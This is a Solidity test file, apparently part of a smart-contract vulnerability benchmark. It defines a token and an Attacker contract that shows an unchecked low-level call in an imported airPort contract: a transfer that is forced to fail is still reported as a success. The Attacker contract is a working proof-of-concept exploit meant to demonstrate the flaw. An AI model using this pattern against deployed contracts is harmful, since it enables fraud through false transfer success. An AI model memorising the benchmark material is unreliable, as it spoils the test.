pragma solidity ^0.4.24;

import "../dataset/unchecked_low_level_calls/0x4b71ad9c1a84b9b643aa54fdd66e2dec96e8b152.sol";

// A well-behaved ERC20-like token. Used honestly in the functional check, and
// used in the exploit without any balance/allowance so transferFrom reverts.
contract GoodToken {
    mapping(address => uint) public balanceOf;
    mapping(address => mapping(address => uint)) public allowance;

    function mint(address to, uint v) public {
        balanceOf[to] += v;
    }

    function approve(address spender, uint v) public returns (bool) {
        allowance[msg.sender][spender] = v;
        return true;
    }

    // selector == keccak256("transferFrom(address,address,uint256)")
    function transferFrom(address from, address to, uint v) public returns (bool) {
        require(balanceOf[from] >= v);
        require(allowance[from][msg.sender] >= v);
        balanceOf[from] -= v;
        balanceOf[to] += v;
        allowance[from][msg.sender] -= v;
        return true;
    }
}

// Calls airPort.transfer with a token transfer that is guaranteed to fail.
// State is recorded in THIS contract's frame (not inside the reverting callee),
// so it persists. If airPort reports success although no tokens moved, the
// unchecked low-level call has been demonstrated.
contract Attacker {
    airPort public target;
    uint public successes;
    uint public phantomAmount;

    constructor(address _target) public {
        target = airPort(_target);
    }

    function attack(address token, address to, uint v) public {
        address[] memory tos = new address[](1);
        tos[0] = to;

        uint balBefore = GoodToken(token).balanceOf(to);
        // Attacker has no balance and no allowance -> inner transferFrom reverts.
        bool ok = target.transfer(address(this), token, tos, v);
        uint balAfter = GoodToken(token).balanceOf(to);

        // Vulnerable: ok == true even though nothing was transferred.
        if (ok && balAfter == balBefore) {
            successes++;
            phantomAmount += v;
        }
    }
}
